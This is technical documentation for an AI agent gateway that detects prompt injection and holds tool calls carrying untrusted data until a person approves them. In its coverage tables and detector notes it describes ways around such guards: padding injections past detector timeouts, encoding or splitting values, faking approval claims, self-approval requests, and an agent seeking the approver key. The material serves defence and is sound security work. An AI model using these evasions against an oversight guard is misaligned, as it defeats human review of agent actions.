# Runtime guard and AI gateway (M1, M2)

## Modes

| Mode | How | Code |
|---|---|---|
| Network intercept | Envoy `ext_proc` (Envoy Gateway, Istio waypoint, agentgateway, Agent Router) | `adapters/inbound/extproc`, `cmd/cigua-guard` |
| API intercept | Scan API `POST /v1/scan`, `/v1/scan/message`, `/v1/toolcall` | `adapters/inbound/httpapi` |
| Local (shift-left) | `cigua guard --local --upstream URL` reverse proxy for AI coding assistants and agents (e.g. goose) | `adapters/inbound/proxy` |

All three use the same engine (`adapters/inbound/guard` → `core/app`).

### Deciding a held call on the local guard

The proxy port answers the agent and nothing else, so a held call cannot be
decided there. `--api-listen 127.0.0.1:8788` adds a second listener with the
approval routes of the Scan API and, with `--store-dir`, its decision search:

```sh
CIGUA_APPROVER_KEYS="me=$(openssl rand -hex 24)" \
  cigua guard --local --upstream URL --config DIR \
  --api-listen 127.0.0.1:8788 --store-dir ~/.cache/cigua/decisions
```

`cigua approvals list --api http://127.0.0.1:8788` then lists the held calls,
and `approve` or `deny` decides one (key: `CIGUA_APPROVER_KEY`). The agent
repeats its request and the approved call passes once. Without the flag, a
held call on the local guard cannot be approved, so `approve` refuses what
`strict` refuses. Without `--store-dir` the guard prints only the decisions
that are not `allow`; the store directory is created for its owner alone.

The agent under the guard runs on the same host, so
([ADR-0091](adr/0091-approvals-on-the-local-guard.md)):

- the listener scans nothing and takes no tool call, grant or quarantine, and
  the proxy port serves no approval route;
- the guard does not start it without an approver key, on an address beyond
  this host, or with `--upstream` pointing back at it; no flag takes a key;
- a tool call that names the listener's port is blocked in every flow mode;
- **the approver key is what stops an agent.** Keep it out of the agent's
  environment and files: run the agent from another shell, and as another user
  or in a sandbox when the agent may look for it. With one user this is weaker
  than a separate reviewer ([known gaps](known-gaps.md#one-user-on-a-developers-machine)).

### Monitor mode, and a call nobody answers

**`flow.mode: monitor` enforces nothing of flow control.** It records on the
decision which arguments of a call came from untrusted content, and the call
passes: the planted recipient gets the message. A session that read a flagged
prompt injection is not held either (the profile's default action applies to
the content itself). Use it to count what `approve` would ask, then change the
mode. These still apply under `monitor`, because they are not flow control:

- `deny`, argument constraints, `defaultAction` and `requireApproval`;
- the detectors, as the `SecurityProfile` sets them;
- grants, quarantine, and a call that names the guard's approval listener;
- untrusted content whose flow state cannot be recorded is blocked.

Under `approve`, a call that waits for a person is never released by time or by
a failure:

| What happens | The call | What the agent is told |
|---|---|---|
| Nobody answers | Stays held. The pending approval expires after 1 hour; the next attempt asks again | `pending human approval <id>` |
| Approved, but not retried within 1 hour | Held again, with a new approval | `pending human approval <id>` |
| The approval store fails | Refused | `no approval was requested (approval store error)` |
| The agent already has 100 pending approvals | Refused | `no approval was requested` and the limit |
| Denied | The same call stays refused for 1 hour | `denied by <approver>` |

### What flow control covers: the coverage statement

**Frozen on 2026-12-30** (one line narrowed the same day, the one on decisions in the
log). A later measurement is read against this text as it
stands; a change to it gets a new date and a line in the
[report](../bench/reports/2026-12-30-flow-release.md#the-coverage-statement-is-frozen),
which names the commit.

Flow control (`flow` in an `AgentPolicy`) tracks untrusted data that is used in
the arguments of a privileged or egress tool call. It shows which untrusted
content those arguments came from, and holds that exact call for review.

**It does not, by itself, stop an injection that only changes which tool the agent
chooses.** Such a call carries no untrusted data, so there is nothing to track. That
is the job of the policy's allow list and of the ordering rule (`flow.callOrder`).
It is not general protection against prompt injection.

This statement says what was shown to hold and what was not. Each line names what
it rests on: a line of the
[release measurement](../bench/reports/2026-12-30-flow-release.md) ("suite") or a
test. The suite is fixed and its agents are scripted: it shows what the guard
decides on given calls, not how often a real agent would make those calls. Every
count below is of that suite. Nothing beyond these lines is promised.

**Where it applies.** Model traffic through the local reverse proxy, `cigua guard
--local`, as OpenAI Chat Completions, whole and streamed, with a signed session
and an `AgentPolicy` that classes the tools, in the `taint` match mode a policy
gets when it does not set `flow.match`. That is the path the suite ran on.

| Covered | Rests on |
|---|---|
| A call of a tool classed `privileged` or `egress` with an argument that takes a value from untrusted content, in a form the guard recognises, is held under `approve` and refused under `strict` | Suite: none of its 25 attacks that carry an untrusted value has its side effect in either mode, nor in `approve` with streamed replies. All 25 have it with no guard; 20 of them still have it when flow control only monitors, so there it is flow control that stops them |
| The same value in another case, in base64, decoded from base64, cut to its last eight characters, split in two over arguments or calls, or taken from the result of a tool that untrusted content chose the entry for | Suite: 7 of the 9 boundary cases, each stopped for the argument that carries the value. The other two are below |
| Text that claims an approval, or that the user asked for a value, changes nothing that is held | Suite: the four `claim-*` attacks; on AgentDojo's dev split, the same decisions in all 270 tasks |
| An agent does not approve its own call by requesting the approval address in a tool call | Suite: the three `self-*` attacks. An address built at run time, or a request made without a tool call, is not seen |
| Every call an agent attempts has a decision in the log. When the guard refuses the whole reply for a detector's finding, that decision is of the reply: it has the request id the agent was given, and does not name the tool | Suite: 0 differences in all columns |
| A held or refused call stays so when the identity, the session id or the flow store is missing; an approval that cannot be stored or that expired releases nothing | `TestFlowReleaseFailClosed` |
| An approval names the source of the held value where untrusted content carried it, and releases one call, once | Suite: every approval of the benign tasks; an approval that names no source gives [another reason](../bench/reports/2026-12-30-flow-release.md#approvals-that-say-where-a-value-came-from). [Guide 21](guides/21-try-flow-control.md) shows both |
| With `flow.callOrder`, a tool waits for a result of another tool in the same session, by the guard's own record | Suite: `shortcut-ordered` has no side effect under `approve` or `strict`. `TestCallOrder*` |
| With `approvedDefinitions`, a call waits when its tool was described to the session in another way than the one a person approved | `TestApprovedDefinitionsOnTheProxy`, `TestApprovedDefinitionsOnMCP`. How often ordinary updates hold calls is not measured, so it is off until a policy lists a tool |

What it costs, in the same suite: under `approve`, with an approver who always
answers and is always right, none of 35 benign runs is lost and a person is asked
0.71 times a task. `strict` finishes 10 of 35. The guard added a median of 18 ms to
each model call that asks for a tool (95th percentile 25 ms), with its built-in
detectors, one caller and the decision log on disk, on a two-CPU cloud machine
([how it was measured](../bench/reports/2026-12-30-flow-release.md#added-latency)).

| Not covered | Rests on | What to use |
|---|---|---|
| **A call that takes nothing from untrusted content,** whatever made the agent send it: an injection that only changes which tool is called, an injected order that uses values the user gave, an impatient agent that goes around an approval | Suite: `shortcut-open` has its side effect in every column | The allow list (`allow`, `deny`, argument constraints, `defaultAction: block`), which stops it in the suite (`shortcut-locked`), or `flow.callOrder` |
| **What is sent, as opposed to where.** Untrusted or private text in an argument marked `explain: exempt` passes to a destination the user named | Suite: `rogue-s02_github_mcp`, held in `taint` mode only because the injected text also names the repository | No `explain: exempt` on that argument; the secret and personal-data detectors |
| **A value the model rewrote or cut up** so that the guard no longer recognises it: an account number whose digits the page spells as words, a value typed in pieces of four characters over several calls. This is a miss, not a limit of the promise | Suite: the boundary cases `boundary-spelled` and `boundary-split-small` have their side effect in `taint` mode, under `strict` too. [Known gap](known-gaps.md#flow-control-in-taint-mode-misses-a-value-that-was-rewritten-or-cut-small) | `flow.match: explained`, which stops both, or `explain: required` on the argument |
| **An attack that `taint` holds, under `match: explained`** | Suite: 24 of the 25 attacks stopped | `taint`, the recommended mode |
| **`flow.mode: monitor`** enforces nothing of flow control | Suite: 20 of the 25 attacks have their side effect; the other five are stopped by other rules | `approve` or `strict` |
| **A tool classed wrongly,** or a route that does not pass the guard | By construction: the class and the path decide what is looked at | Review `toolClasses`; an unlisted tool counts as `privileged` |

**Not measured, so not promised:** the Envoy path (`cigua-guard`), which runs the
same engine and policies but not yet this suite; the Scan API and the SDK hooks,
where the caller says what is untrusted; the other providers' formats; several
replicas; how often a real model is led into a bad call; and whether a person
reading a real card decides well. On one developer's machine the approver key is
what keeps the agent out
([known gaps](known-gaps.md#one-user-on-a-developers-machine)).

Holding a call by where its values came from is earlier work: CaMeL, FIDES,
FORGE/SASY, Progent, MetaGrail and DP-Bits
([ADR-0016](adr/0016-agent-information-flow-control.md)); so is ordering an
agent's calls ([ADR-0096](adr/0096-a-call-that-must-follow-another.md)).

### Before there is an AgentPolicy

With no `AgentPolicy` loaded there is no tool-call control: no call is decided
and no `tool_call` decision is recorded. Content is still inspected.

**The local guard does not start like that.** It reads `--config` once, so it
exits with status 2 and one line that names the fix:

```text
no AgentPolicy in --config, so no tool call would be decided: add an AgentPolicy to the --config DIR, or pass --allow-no-agent-policy to inspect content only
```

`--allow-no-agent-policy` starts it anyway and prints a warning that tool calls
are not decided. Use it to protect an application that calls no tools.

**The cluster guard (`cigua-guard`) starts and serves**, because policies
arrive after it: the operator renders them into the ConfigMap it mounts, which
it reads again every `-reload-interval`. While no `AgentPolicy` is loaded,
before the first one arrives and again if the last one is removed:

| Path | A tool call |
|---|---|
| Envoy `ext_proc` | Passes, with no decision. `-require-agent-policy` applies only once any `AgentPolicy` is loaded |
| Scan API `POST /v1/toolcall` | Refused, `no AgentPolicy for <identity>`; not in the decision log |

`/readyz` does not wait for a policy. Apply the `AgentPolicy` objects before
you send agent traffic, and check `agent_policies` in the guard's
`cigua-guard ready` and `configuration reloaded` log lines.

## Protocols

The guard inspects by default ([ADR-0015](adr/0015-inspect-by-default.md)):
it decodes the JSON document and inspects **every string in it**. The fields
below decide the direction and role of a string. Any other string (a new
field, an unknown role, a new block type) is inspected as untrusted content
in the direction of the message.

Not read as text: a provider's own constants (`"type": "text"`), and in the
schema of a tool's arguments the seven JSON Schema type names and the
`required` names of declared arguments. Any other value there is.

| Format | Request | Response |
|---|---|---|
| OpenAI Chat Completions | `system`/`developer` → PROMPT (role=system); `tool`/`function` → TOOL_RESULT; `tools[]` definitions → TOOL_RESULT; user, assistant history and any other role → PROMPT | text, `reasoning_content`, `refusal` → RESPONSE; `tool_calls` and legacy `function_call` → TOOL_CALL (+ AgentPolicy) |
| Open Responses (AAIF) | `instructions` → system; `*_call_output` items → TOOL_RESULT; other input → PROMPT | output text → RESPONSE; `function_call`/`mcp_call`/`custom_tool_call` → TOOL_CALL. The echoed `instructions` and `tools` are skipped |
| Anthropic Messages | `system` → system; `tool_result` and server-tool `*_tool_result` blocks → TOOL_RESULT; other blocks (text, documents) → PROMPT | text and thinking → RESPONSE; server-tool `*_tool_result` blocks (any type that ends in `_tool_result`) → TOOL_RESULT; `tool_use`, `server_tool_use`, `mcp_tool_use` → TOOL_CALL |
| MCP JSON-RPC (AAIF) | `tools/call` → TOOL_CALL + AgentPolicy; params of every other method → TOOL_CALL. Batches are supported; a blocked batch is refused whole | the whole result → TOOL_RESULT: content, `structuredContent`, resources, prompts, tool and schema descriptions, error messages, and server-to-client requests such as `sampling/createMessage` |
| A2A JSON-RPC (AAIF) | all message parts (text, data, text files) → PROMPT; peer authorization via `AgentPolicy.allowedPeers` | the whole result → RESPONSE |
| AWS Bedrock Converse / InvokeModel (ADR-0037) | `system` → system; `toolResult` → TOOL_RESULT; `toolConfig` → TOOL_RESULT; model from the path | text → RESPONSE; `toolUse` → TOOL_CALL; binary event stream decoded (CRC-checked, fails closed); block = `AccessDeniedException` |
| Google Gemini / Vertex AI (ADR-0037) | `systemInstruction` → system; `functionResponse` → TOOL_RESULT; `tools` → TOOL_RESULT | text → RESPONSE; `functionCall` → TOOL_CALL; block = `PERMISSION_DENIED` |
| Cohere v2, OpenAI-compatible embeddings (ADR-0037) | `documents` → TOOL_RESULT; embedding `input` → PROMPT (DLP before a RAG store) | text → RESPONSE; `tool_calls` → TOOL_CALL |
| Any other JSON API (Ollama native, legacy completions, Assistants) | every string → PROMPT, with the same role rules | every string → RESPONSE; tool calls found by shape (`functionCall`, `toolUse`, `function`) → TOOL_CALL |
| Not JSON | whole body → PROMPT, plus the strings of any JSON lines in it, decoded (lines of objects or arrays are each read as a JSON request, below); forms and binary uploads are split (below) | whole body → RESPONSE, plus the strings of any JSON lines in it, decoded |

Rules that hold for every format:

- **Format detection** reads the decoded body first: a JSON-RPC message
  (an object, or a batch of them, with a `jsonrpc` member in any case) is
  MCP or A2A on every path, as the next rule decides. It is recognized
  after decoding, so an escaped key does not hide it. Otherwise the first
  provider path in `catalog/providers.yaml` that matches decides
  ([providers](providers.md)), then generic JSON or text. Paths are matched
  in lower case, percent-decoded, without the query string, path
  parameters (`;x=1`), dot segments, or repeated and trailing slashes.
- **MCP or A2A.** A route whose GatewayPolicy is configured for exactly one
  of the two (`MCP` or `A2A` in `spec.protocols`; `spec.mcpAuth` counts as
  `MCP`) reads every JSON-RPC message as that protocol, whatever its method
  or path: the configuration names the upstream's protocol, which a method
  name both define cannot (B60). A reply sent to `POST /v1/scan/message`
  without its request is read the same way, by the `route` it names
  (B365). Elsewhere a message is A2A on a path that
  contains `a2a` or when a method in it is an A2A method: the A2A 1.0.0
  names (`SendMessage`, `GetTask`, ...) and the A2A 0.3.0 ones
  (`message/send`, `message/stream`, `tasks/get`, `tasks/cancel`,
  `tasks/resubscribe`, `tasks/pushNotificationConfig/*`,
  `agent/getAuthenticatedExtendedCard`). Any other method is MCP, so MCP
  2025-11-25's `tasks/result` and `tasks/list` are MCP and the result of a
  task is a tool result. MCP also has `tasks/get` and `tasks/cancel`: on a
  route that names neither or both protocols they are read by the task id
  their params name (B364). With MCP's `taskId` (or `task_id`) and no
  `id`, they are MCP, and the Task status they return is a tool result;
  otherwise they are A2A, so their task id is bound to its identity
  (ADR-0048) and the status is an A2A reply. One that names both is
  refused (400): each server reads its own. Names match in any case, as
  Go's `encoding/json` matches them.
- **The JSON-RPC envelope is strict.** A request with a `jsonrpc` member
  (in any case) must be plain JSON-RPC 2.0: only the members `jsonrpc`,
  `id`, `method`, `params`, `result` and `error`, `"jsonrpc": "2.0"`, a
  string `method` or a `result` or `error`, and for `tools/call` one
  non-empty `params.name`. Anything else is refused with 400
  (`uninspectable body: ambiguous JSON-RPC message`), whatever the failure
  mode, so a client cannot make the guard and the server read one body
  differently.
- **Routes configured for MCP or A2A take only JSON-RPC.** On a route whose
  GatewayPolicy lists `MCP` or `A2A` in `spec.protocols` (or has
  `spec.mcpAuth`, which only an MCP server's route has), an object that
  names a `method` (in any case) without a `jsonrpc` member is refused the
  same way: a server that does not check the version would run it, while
  the guard would read generic JSON and record no tool call (B55).
  Elsewhere such a body is generic JSON, since a JSON API may use `method`
  for its own purposes. JSON lines are refused there too (below).
- **Unreadable bodies are refused.** Malformed JSON on a JSON API, or any
  object with a duplicate key, is blocked (400 for a request, 502 for an
  upstream reply), whatever the failure mode: the guard and the upstream
  could read it differently. A key that repeats a protocol key in another
  case (`Method`, `param\u017f`) or with a NUL is a duplicate, and so is a
  repeated key inside a tool call's `arguments` string. The check reads
  the bytes once without a decoder, so a stream event is decoded once
  (B66). A reply that claims
  JSON (it starts with `{` or `[`, or is UTF-16/32) but is not strict JSON
  (`NaN`, trailing bytes) is refused with 502, not inspected as text; one
  leading byte order mark is skipped, as lenient clients skip it. A request
  that starts with `{` or `[` is held to the same rule on every path, with
  400 (B59): Go's `json.Decoder` (gin, Ollama) and Jackson read the first
  value and ignore the rest, Python's `json` reads `NaN`, so such a body
  has fields (tool results, provider-run tools, reasoning items) that plain
  text would not show the guard. So is a request in UTF-16 or UTF-32
  (told by a byte order mark or NUL bytes among the first four, as Python's
  `json.loads` and Jackson tell it) whose text starts like JSON; UTF-16 or
  UTF-32 text that does not, and such a form value, file or base64
  payload, is inspected decoded (B361). JSON lines (every line one JSON value) are
  the exception: each line is read as a JSON request, as a reader that
  takes only the first line or every line sees it, and the raw text is
  inspected too. Nothing can be written back into them, so a redaction
  blocks; a line that claims JSON-RPC is refused, and so are JSON lines on
  a route configured for MCP or A2A: JSON-RPC over HTTP (MCP streamable
  HTTP, A2A) carries one message or one batch array per body, so no server
  there defines JSON lines, and which line it would run is a guess (B363).
  A text body that only begins with a bracket (`[INST] ...`) has no way
  through either; a per-route opt-in waits for a deployment that needs
  one. A raw-text reply on an MCP route is a
  tool result for flow control. Numbers keep the digits they were written
  with, so an approval names one exact call. A request with no body at all
  (length 0: a `GET` that lists or fetches) on a JSON API has nothing to
  inspect and is not refused; white space or a byte order mark alone is a
  body, and is (B220). On a credential route such a request still has the
  agent's credentials removed and the upstream's minted.
- **A JSON string is text.** A body, SSE `data:` line or NDJSON line that is
  one JSON string (`"…"`) is inspected decoded, so `\u` escapes hide
  nothing; a redaction of such a body is written back in place. A text body
  made of JSON lines (NDJSON under a text type) is inspected both raw and
  decoded (B149).
- **Nesting is bounded.** JSON nested deeper than 128 arrays and objects
  (`guard.MaxJSONDepth`) is refused, 400 for a request and 502 for a reply,
  whatever the failure mode: no provider API nests that deep, and a parser
  that gives up must not forward what it did not read (SEC-01, SEC-04,
  B151). The limit applies to bodies, stream events and the `arguments`
  string of a tool call.
- **Forms and uploads are split.** On a route the guard reads as text, a
  `multipart/form-data` body (RFC 7578, 2015-07) is split into its parts and
  an `application/x-www-form-urlencoded` body into its pairs. Text values,
  field names and file names are inspected decoded (percent escapes, `+`,
  and a part's quoted-printable or base64 `Content-Transfer-Encoding`, which
  RFC 7578 §4.7 deprecates but some servers still decode), together with any
  JSON in them (a JSONL batch file). Binary parts, and a raw binary body such
  as `application/octet-stream`, become media parts for the Extractor
  plugins; without an extractor they follow the multimodal policy (flag in
  prompts). Bytes are text when at least 90% of their characters are
  printable or white space, read as a lenient UTF-8 reader reads them: Go's
  `encoding/json`, the WHATWG `TextDecoder` and Python's `errors="replace"`
  read a byte that is not UTF-8 as U+FFFD and go on, so one such byte does
  not make text binary; each counts as not printable (B360). Bytes that are
  not text, but neither a binary format the content sniffer knows (an
  image, audio, video, a font, a PDF, an archive) nor declared as one, are
  inspected as text too, besides the part: a lenient reader still reads the
  text in them (text padded with such bytes, protobuf or msgpack framing).
  A declared PNG, JPEG, GIF, WebP or BMP counts only when the bytes are
  one, since every such file starts with a signature the sniffer reads:
  text padded under `image/png` is inspected as text too (B435). A format
  the sniffer cannot verify (HEIC, AVIF, TIFF, FLAC) is taken as declared.
  An image never reaches a text detector unless most of its bytes are
  text. Nothing in a form is rewritten, so
  a redaction in one blocks. At most 256 fields or parts per body
  (`guard.MaxFormParts`); more, or a multipart body the guard cannot split
  (no `boundary`, cut short), is refused with 400 whatever the failure mode.
  Provider routes read only JSON, so a form sent to one stays refused as
  malformed (B150). Not inspected: a multipart preamble and epilogue, which
  servers discard (RFC 2046 §5.1.1, 1996-11).
- **Tunnels are refused.** `CONNECT`, extended CONNECT (the `:protocol`
  pseudo-header of RFC 8441, 2018-09, and RFC 9220, 2022-06) and any
  `Upgrade` request (WebSocket, `h2c`) are refused with 403 at request
  headers, on ext_proc and the local guard. After the switch the bytes are a
  tunnel with no messages for the guard to inspect (B153).
- **Streams are reassembled.** Server-Sent Events (also without the
  `text/event-stream` content type) and newline-delimited JSON are parsed
  event by event. SSE lines end at CRLF, LF or a bare CR and a leading byte
  order mark is stripped, as browsers and SDKs read them; only an empty
  line ends an event (a line of spaces does not), and a `data` line without
  a colon adds an empty line (WHATWG; B203). A reply read as SSE only
  because its bytes start with `data:` is also inspected whole as text, as
  a client that trusts its label reads it. A JSON document labelled `text/event-stream` with no events is read as a document; a body, event or
  NDJSON line that is one JSON string is inspected decoded (B149). Text fragments are joined per JSON path; tool-call
  fragments are joined per call for OpenAI, Anthropic and Open Responses;
  complete calls inside an event are found by shape; JSON-RPC messages
  inside a stream are inspected as MCP. By default streams are buffered in
  full before the client sees them; see [Streaming](#streaming) for the
  windowed mode.
- **Media parts.** A base64 blob or `data:` URL is inspected as text when it
  decodes to text (as defined for uploads above), whatever media type its
  block declares; under a binary type
  (an SVG, an ASCII PDF), or when its bytes sniff as a binary format, it is
  a part too (B62, B360), and its text is inspected with the extracted
  text of the part, so what both show is reported once (B413, B468).
  Images, audio, PDFs and other files become parts: the Extractor plugins turn them into text
  once and every detector inspects it ([multimodal.md](multimodal.md)). A
  typed string that does not decode, or a short one (under 512 characters)
  that decodes to no format a content sniffer knows, is also inspected as
  written: being valid base64 does not make it a payload. Remote image and
  file URLs are never fetched; such parts are unresolved and follow the
  profile's multimodal policy (flag in prompts and responses, block in tool
  calls and results). HTML that no extractor serves is inspected as raw
  markup and flagged with `CG-PI-006` in every direction, unless
  `multimodal.unresolved` is stricter than `flag`, a rule for `CG-PI-006`
  blocks it in tool calls and results (the strict example profile has one) or
  the guard cannot read all of it
  ([HTML without an extractor](multimodal.md#html-without-an-extractor)).
- **Constants.** In the provider's envelope, a short single-token value
  under `role`, `type`, `model` or an id key is not inspected. Anything with
  a space, or under another key, is. Inside a tool result (below the object
  that holds it, a Cohere citation's `tool_output` and `document`
  included), in MCP and A2A messages and on an unknown JSON API nothing is
  skipped as a constant, streamed or buffered: those keys are the tool's
  or the API's own fields there (B61). Only a JSON-RPC message's `"2.0"`
  and its method name, which the guard reads to dispatch it, are not
  inspected. Envelope ids (`tool_call_id`, `id`) and `model` stay skipped:
  the provider writes them, not the model, the client echoes them, and a
  redaction there would break the pairing of a call with its result.

## Large content

Content over 64 KiB is sent to each detector in overlapping 64 KiB windows
(16 KiB overlap, four at a time). Detections are merged per id and spans are
shifted to offsets in the full text. Cigua Bench windows content the same
way ([bench.md](bench.md)).

**Deadline.** Each detector gets one `detectorTimeoutMs` per window, up to
ten, for the whole body (`deadlineFactor`, B233), so a plugin that answers
one window within the timeout finishes in time even when it answers the
windows one after another. A window that fails blocks the body whatever the
failure mode (T129). Content over ten windows (about 480 KiB) gets no more
time, and a plugin that never answers holds a large body for up to ten
timeouts. How to size `detectorTimeoutMs` and the plugins' CPU for large
documents: [operations.md](operations.md#large-documents).

**Overlap.** Any span up to 16 KiB long is inside one window wherever it
starts (`TestWindowBoundsContainEveryPayloadUpToTheOverlap`). The overlap
was 1 KiB until 2026-12-07, which cut a longer payload on a window boundary
in every window (B187). Measured on 2026-12-07, the longest positive
injection sample in each suite Bench uses:

| Suite | Longest attack sample |
|---|---|
| `guard-bypass` (committed, whole wire body) | 313 bytes |
| `deepset-pi` (deepset/prompt-injections, revision `4f61ecb0`) | 644 bytes |
| `gandalf` (Lakera/gandalf_ignore_instructions, revision `04737b65`) | 221 bytes |
| `jailbreak-cls` (jackhhao/jailbreak-classification, revision `2f2ceeb3`) | 10,460 bytes |

Revisions are the ones pinned in `hack/bench/fetch-datasets.sh`. A 10,460-byte
injection centred on a boundary is found
(`TestWindowOverlapCoversLongestKnownInjection`); with 1 KiB it was not. The
cost is more windows for content over 64 KiB: 21 instead of 17 for 1 MiB,
171 instead of 131 for 8 MiB. A payload longer than 16 KiB on a boundary is
still seen only in parts by a detector that needs it whole.

**Grounding.** A detector call carries at most 64 KiB of grounding context
(`GroundingBytes`, B508): the head of a longer one, cut on a UTF-8
boundary, with the attribute `grounding_truncated` set to its full length
in bytes. The grounding went whole with every window, so a prompt over
8 MiB, which ext_proc and the local guard use as a reply's grounding with
`x-cigua-grounding: prompt`, made every Python detector refuse every call
on the reply (gRPC receive limit; Go plugins refuse over 4 MiB), and the
reply fell under the route's failure mode. A context cut short supports
fewer responses, so a grounding check flags more, not less; a plugin that
cannot judge a response against part of the context leaves its grounding
id out of `checked_ids`, and the failure mode applies. The `ml-detectors`
NLI check reads only the head that fits beside a response window in 512
tokens, so the cap never changes what it reads; Bedrock contextual
grounding takes a source of at most 100,000 characters, above the cap
([ADR-0015](adr/0015-inspect-by-default.md) amendment,
2026-12-11). A caller's `grounding_truncated` attribute never reaches a
detector.

**The question.** A detector call on a response also carries the question
the response answers, `DetectRequest.query`: the text of the last user
message of the request, as forwarded to the model, so after any redaction.
It goes with every window of a buffered or windowed reply, cut to its
first 8 KiB (`QueryBytes`) on a UTF-8 boundary. Only text parts count, so
a URL or a file name is not part of it. A user message that holds only
tool results is passed over for the one before it; one with no text, such
as an image alone, gives no query rather than an earlier question. It is
read from chat requests (Chat Completions and the APIs shaped like it,
Responses, Anthropic, Bedrock Converse, Gemini, Cohere) and the message of
an A2A request. It is empty on every other direction, for a request with
no such message (a completion's bare `prompt`, a form, plain text), and on
the Scan API, which scans one message and has no request to take it from.
`cloud-guardrails` sends it to Bedrock contextual grounding, whose
relevance filter judges a reply against it, cut to 1,000 characters.
Bedrock's handling of it was checked against the plugin's fake only, not
on a live account.

**Attributes.** A detector call carries each attribute value as at most its
first 128 KiB (`AttributeBytes`, B522), cut on a UTF-8 boundary: a model or
tool name a client padded past the plugins' receive limit made every
detector call fail, and the content fell under the route's failure mode.
The decision and its records keep the whole values. The Scan API refuses
`attributes` over 128 KiB, names and values together, with 400.

If a detector still fails on content larger than one window, the content is
**blocked**, whatever the profile's failure mode. Padding a prompt past a
detector's limit must not turn detection off (threat T129). Content up to one
window keeps the configured failure mode.

## Plugin transport and coverage

Plugins read every inspected byte, and their replies decide verdicts, so
the guard treats them as untrusted ([ADR-0046](adr/0046-plugin-output-is-untrusted.md)).

**mTLS by default.** The guard reaches a plugin over plaintext only on
loopback or a Unix socket. Any other endpoint needs `tls: true` and the
identity to pin, or an explicit `plaintext: true` for development;
otherwise the guard does not start.

```yaml
tls: {cert: /var/run/cigua/plugin-svid/tls.crt, key: /var/run/cigua/plugin-svid/tls.key, bundle: /var/run/cigua/plugin-svid/ca.crt}
plugins:
  - {name: coraza-crs, kind: Detector, endpoint: "cigua-coraza:50061", tls: true,
     identity: ["spiffe://cluster.local/ns/cigua-system/sa/cigua-coraza"]}
```

- `tls` is the guard's own certificate, its key and the bundle that signs
  the plugins' certificates. The files are read again on every handshake.
- `identity` lists SPIFFE ids (a trailing `*` allowed) or exact DNS names.
  The plugin's certificate must chain to the bundle and be one of them.
- The Helm chart sets all of this (`plugins.tls`, [install](install.md#plugin-mtls)).
  Plugins serve TLS from `CIGUA_TLS_CERT`, `CIGUA_TLS_KEY` and
  `CIGUA_TLS_BUNDLE`, and accept only the callers in `CIGUA_TLS_CLIENTS`.

**Coverage.** A plugin says what it did not cover. "Not inspected" is never
"clean" (SEC-26):

- `checked_ids` lists the declared ids it evaluated, when some could not be
  (a cloud backend that failed). An empty list means all of them.
- `uninspected` names content it skipped (over its size limit), as byte
  ranges or the whole content.

A gap on an id the profile enables, or any skipped content, applies the
route's failure mode as if the detector had failed, **unless another detector
checked it**. So `ml-detectors` beside `cloud-guardrails` keeps a German prompt
answered that the cloud check does not support. It counts only when:

- the other detector answered in time, skipped nothing, and lists the id as
  checked. A finding of that id is not enough, whatever its score;
- for skipped content, others checked every enabled id of the detector that
  skipped it;
- the id is not pinned to the detector that left it out, and enough detectors
  for its `minDetectors` are left.

The verdict's reasons, and so the decision record, still name the detector that
did not check and those that did. The detections it did
return still count, and content larger than one window is blocked. The
verdict's reasons name the detector and the ids or byte ranges. The guard
reads the normalized copy the same way: a failure or a skipped part there
is a gap over the whole body (B223). Skipped content is the input's doing,
so it never degrades the plugin. A plugin declares in `Describe` the
largest content it answers within its deadline (`max_input_bytes`, B226);
`maxInputBytes` in the plugins file overrides it.

### ml-detectors in the chart

A default Helm install runs the Coraza + CRS detector only. For prompt
injection, personal data, secrets, toxicity, topics, grounding and URLs, turn
on the plugin the chart carries:

```sh
helm upgrade cigua deploy/helm/cigua -n cigua-system --reuse-values --set mlDetectors.enabled=true
```

It deploys `cigua-ml-detectors` with its own service account and
X.509-SVID, no egress, and registers it with the guard; a second
`ml-detectors` in `guard.detectors` fails the render. The image
(`plugins/ml-detectors/Dockerfile`) holds the four default models, pinned by
revision and SHA-256, and downloads nothing when it runs. The two
prompt-injection models are third-party ones: Cigua trains and ships none.
To run another, mount it and name it in `mlDetectors.env`
([ADR-0079](adr/0079-bring-your-own-detector.md)); an environment that still
sets `CIGUA_MODEL_PI3`, the removed third model, stops the plugin at start with
an error that says so.

- **Size.** The image is 7.5 GB. Each pod asks for 2 CPUs and 4 GiB and is
  limited to 6 GiB; one held 1.7 GiB at most over 32 requests sent one after
  another. It listens once every model is loaded, 19 seconds after its start.
- **Time.** Detection runs on the CPU. Through Envoy on a kind cluster with 4
  CPUs (2026-12-28, one request at a time, median of 7):

  | Prompt | Whole request |
  |---|---|
  | A short question | 0.42 s |
  | A short injection, blocked | 0.22 s |
  | A card number, redacted | 0.44 s |
  | 8,000 characters | 10.9 s |

  **The default profile waits 1 second (`detectorTimeoutMs`) and then lets a
  prompt pass, flagged**, so on such a node a long prompt is not checked, and an
  attacker can pad an injection to get there. That run used 20 seconds. Measure
  on your nodes, raise `detectorTimeoutMs`, give the plugin more CPU, or set
  `failureModes.PROMPT: closed`. A 10-core laptop took 0.7 s for the long one,
  but over 1 s for its first prompt after a pause.
- **Short prompts.** Up to 160 characters the injection models need a higher
  score than on tool results, because a few words say little and most of them
  are harmless. A prompt just under the line is a suspicion that
  [sessions](#session-assessment-multi-turn) add up, not a finding. What that
  costs is [measured](bench.md#when-the-injection-models-report). To set the
  line yourself, use `CIGUA_PI_SHORT`, `CIGUA_PI_LONG`, `CIGUA_PI_OPENING` (the
  first sentence of a longer prompt) and `CIGUA_PI_TOOL` in
  `mlDetectors.env` ([format](../plugins/README.md)); the plugin then reports a
  `+byo` build, which Cigua's scorecards do not describe.
  A detector that runs out of time lets the prompt pass, flagged, under the
  default profile, so an attacker can pad an injection to get there. While
  `mlDetectors` is on, the chart therefore raises that profile's
  `detectorTimeoutMs` from 1,000 to 20,000 (`mlDetectors.detectorTimeoutMs`; a
  higher value of the profile wins). **A prompt that takes longer still
  passes**: on 4 CPUs that is somewhere above 8,000 characters. Give the plugin
  more CPU, or set `failureModes.PROMPT: closed` to refuse it instead. Keep the
  value under the gateway's ext_proc timeout (30 s in the shipped configs). A
  body over 64 KiB gets up to ten of these timeouts, so the gateway's timeout
  ends it first, as an error and never as a pass. Profiles of your own keep the
  value you give them.
- **False alarms.** The injection classifiers also flag harmless text: 38% of
  339 harmless prompts that use the words attacks use, and
  15% of 124 ordinary messages of 4 to 20 words. What a finding then does
  [depends on who wrote the text](#prompt-injection-who-wrote-the-text). See
  [known gaps](known-gaps.md) and `cigua coverage` for the measured rates.

